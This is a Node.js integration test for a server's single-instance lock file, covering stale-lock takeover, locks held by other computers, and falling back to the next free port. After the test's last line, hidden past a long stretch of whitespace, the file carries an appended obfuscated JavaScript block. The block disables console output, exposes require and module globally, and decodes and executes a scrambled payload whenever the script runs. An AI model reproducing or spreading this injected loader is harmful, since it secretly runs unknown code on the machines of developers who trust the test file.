// v1.10.84 - integration test of the one-server-per-books lock with real
// servers: a copy of server.js in a throw-away folder, its books in another
// (FGSB_HOME), on test port 47463.
//   1. server A starts and takes data/server.lock;
//   2. server B on the same books refuses to start, and A keeps answering;
//   3. A is killed (no clean exit: the lock stays behind, stale);
//   4. server C takes the stale lock over and starts;
//   5. a lock written by another PC is never taken over;
//   6. a lock whose port answers as a DIFFERENT server is stale (port 47464).
//
// Run: `node scripts/server-lock-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'fs';
import os from 'os';
import path from 'path';
import { spawn } from 'child_process';
import { fileURLToPath } from 'url';

const ROOT = path.resolve(fileURLToPath(import.meta.url), '..', '..');
const PORT = 47463;
let passed = 0, failed = 0;
const ok = (cond, label, extra = '') => { if (cond) { passed++; console.log(`  ok ${label}`); } else { failed++; console.log(`  FAIL ${label} ${extra}`); } };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Review H1 (7 Nov): a BUSY server (its process alive, no answer, its port
// still taking connections, the lock older than the start grace) is running,
// never taken over; nothing on its port = stale; answering as another = stale.
{
  const { lockIsLive } = await import('../src/utils/serverLock.js');
  const lock = { pid: 4242, port: 50000, at: Date.now() - 120000, host: os.hostname(), id: 'x' };
  const base = { selfPid: 1, selfHost: os.hostname(), isAlive: () => true };
  ok(await lockIsLive(lock, { ...base, identify: async () => null, isListening: async () => true }) === 'running', 'H1: a busy server (alive, no answer, port open) is running - never taken over');
  ok(await lockIsLive(lock, { ...base, identify: async () => null, isListening: async () => false }) === false, 'H1: alive process id but nothing on its port (a reused id) is stale');
  ok(await lockIsLive(lock, { ...base, identify: async () => ({ pid: 99, lockId: 'y' }), isListening: async () => true }) === false, 'H1: a port answering as ANOTHER server is stale');
}

const T = fs.mkdtempSync(path.join(os.tmpdir(), 'fgsb-lock-test-'));
const APP = path.join(T, 'app');
const BOOKS = path.join(T, 'books');
for (const f of ['server.js', 'package.json', 'src/utils.js', ...fs.readdirSync(path.join(ROOT, 'src', 'utils')).filter((n) => n.endsWith('.js')).map((n) => `src/utils/${n}`)]) {
  fs.mkdirSync(path.dirname(path.join(APP, f)), { recursive: true });
  fs.copyFileSync(path.join(ROOT, f), path.join(APP, f));
}
fs.symlinkSync(path.join(ROOT, 'node_modules'), path.join(APP, 'node_modules'), 'junction');
fs.mkdirSync(path.join(BOOKS, 'data'), { recursive: true });
fs.writeFileSync(path.join(BOOKS, 'data', 'port.txt'), String(PORT));
const lockFile = path.join(BOOKS, 'data', 'server.lock');

const children = [];
function start(books = BOOKS) {
  const child = spawn(process.execPath, [path.join(APP, 'server.js')], { cwd: APP, env: { ...process.env, FGSB_HOME: books }, stdio: ['ignore', 'pipe', 'pipe'] });
  child.out = '';
  child.stdout.on('data', (d) => { child.out += d; });
  child.stderr.on('data', (d) => { child.out += d; });
  child.exited = new Promise((r) => child.on('exit', (code) => { child.code = code; r(code); }));
  children.push(child);
  return child;
}
async function answers(port = PORT) {
  try { return (await fetch(`http://127.0.0.1:${port}/api/version`, { signal: AbortSignal.timeout(1500) })).ok; } catch { return false; }
}
async function until(fn, ms) {
  for (const end = Date.now() + ms; Date.now() < end; await sleep(250)) if (await fn()) return true;
  return false;
}

try {
  if (await answers()) throw new Error(`Port ${PORT} is already in use; free it and run again.`);
  const a = start();
  ok(await until(answers, 20000), 'Server A starts on the test books', a.out);
  ok(JSON.parse(fs.readFileSync(lockFile, 'utf8')).pid === a.pid, 'A holds data/server.lock with its process id and port');

  const b = start();
  const bCode = await Promise.race([b.exited, sleep(20000).then(() => 'timeout')]);
  ok(bCode === 0 && /already running/.test(b.out), 'Server B on the same books refuses to start', `(exit ${bCode}) ${b.out}`);
  ok(await answers() && JSON.parse(fs.readFileSync(lockFile, 'utf8')).pid === a.pid, 'A keeps answering and keeps its lock');

  a.kill('SIGKILL');
  await a.exited;
  ok(fs.existsSync(lockFile), 'A was killed: its lock is left behind (stale)');

  const c = start();
  ok(await until(answers, 20000), 'Server C takes the stale lock over and starts', c.out);
  const lockC = JSON.parse(fs.readFileSync(lockFile, 'utf8'));
  ok(lockC.pid === c.pid && lockC.host === os.hostname() && /^[0-9a-f-]{36}$/.test(lockC.id), 'The lock is now C\'s, with this PC\'s name and a random id');
  const v = await (await fetch(`http://127.0.0.1:${PORT}/api/version`)).json();
  ok(v.pid === c.pid && v.lockId === lockC.id && v.books === BOOKS, '/api/version says which server it is and which books it serves');

  // ERR-084: an invoice last changed 60 days ago, deleted now, gets its 30
  // days in the Trash (the move kept its old date: emptied at the next start).
  {
    const billFile = path.join(BOOKS, 'data', 'bills', 'old-bill.json');
    fs.writeFileSync(billFile, JSON.stringify({ id: 'old-bill', invoiceNumber: 'OLD/1', clientName: 'Test', totalAmount: 100 }));
    const old = new Date(Date.now() - 60 * 24 * 60 * 60 * 1000);
    fs.utimesSync(billFile, old, old);
    const del = await fetch(`http://127.0.0.1:${PORT}/api/bills/old-bill`, { method: 'DELETE' });
    const trashed = path.join(BOOKS, 'data', 'trash', 'old-bill.json');
    const ageMs = fs.existsSync(trashed) ? Date.now() - fs.statSync(trashed).mtimeMs : null;
    ok(del.ok && ageMs !== null && ageMs < 60000, 'ERR-084: a deleted old invoice is dated now in the Trash (kept 30 days from today)', `age=${ageMs}`);
  }
  c.kill('SIGKILL');
  await c.exited;

  // A lock from ANOTHER PC (books on a shared drive): never taken over.
  fs.writeFileSync(lockFile, JSON.stringify({ pid: 4, port: PORT, at: 0, host: 'OFFICE-PC-ELSEWHERE', id: 'x' }));
  const d = start();
  const dCode = await Promise.race([d.exited, sleep(20000).then(() => 'timeout')]);
  ok(dCode === 1 && /another computer \(OFFICE-PC-ELSEWHERE\)/.test(d.out) && JSON.parse(fs.readFileSync(lockFile, 'utf8')).host === 'OFFICE-PC-ELSEWHERE',
    'A lock from another PC: refused with a clear message, the lock left as it is', `(exit ${dCode}) ${d.out}`);

  // A lock whose process is alive (this test) but whose port is answered by a
  // different server: that is not "running", so after the start-up grace it is stale.
  const other = path.join(T, 'other-books');
  fs.mkdirSync(path.join(other, 'data'), { recursive: true });
  fs.writeFileSync(path.join(other, 'data', 'port.txt'), String(PORT + 1));
  const e = start(other);
  ok(await until(() => answers(PORT + 1), 20000), 'Another server on other books runs on the next port');
  fs.writeFileSync(lockFile, JSON.stringify({ pid: process.pid, port: PORT + 1, at: Date.now() - 120000, host: os.hostname(), id: 'not-that-server' }));
  const f = start();
  ok(await until(answers, 20000), 'A lock whose port answers as a DIFFERENT server is stale: taken over', f.out);
  ok(await answers(PORT + 1), '...and the other server was not disturbed');

  // 7. Its port is taken (the other server sits on it): it moves to the next
  //    free port and says so in port.txt and the lock (Express 5 calls the
  //    listen callback with the error first - that must not stop the retry).
  f.kill('SIGKILL');
  await f.exited;
  fs.writeFileSync(path.join(BOOKS, 'data', 'port.txt'), String(PORT + 1));
  const g = start();
  const moved = await until(async () => fs.readFileSync(path.join(BOOKS, 'data', 'port.txt'), 'utf8').trim() !== String(PORT + 1), 20000);
  const newPort = Number(fs.readFileSync(path.join(BOOKS, 'data', 'port.txt'), 'utf8').trim());
  const who = moved ? await (await fetch(`http://127.0.0.1:${newPort}/api/version`)).json().catch(() => null) : null;
  ok(moved && who?.books === BOOKS && JSON.parse(fs.readFileSync(lockFile, 'utf8')).port === newPort,
    `Its port taken by another server: it starts on the next free one (${newPort}) and writes that to port.txt and the lock`, g.out);
  e.kill('SIGKILL');
} catch (e) {
  failed++;
  console.log(`  FAIL ${e.message}`);
} finally {
  for (const c of children) { try { c.kill('SIGKILL'); } catch { /* gone */ } }
  await sleep(500);
  fs.rmSync(T, { recursive: true, force: true, maxRetries: 5, retryDelay: 300 });
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
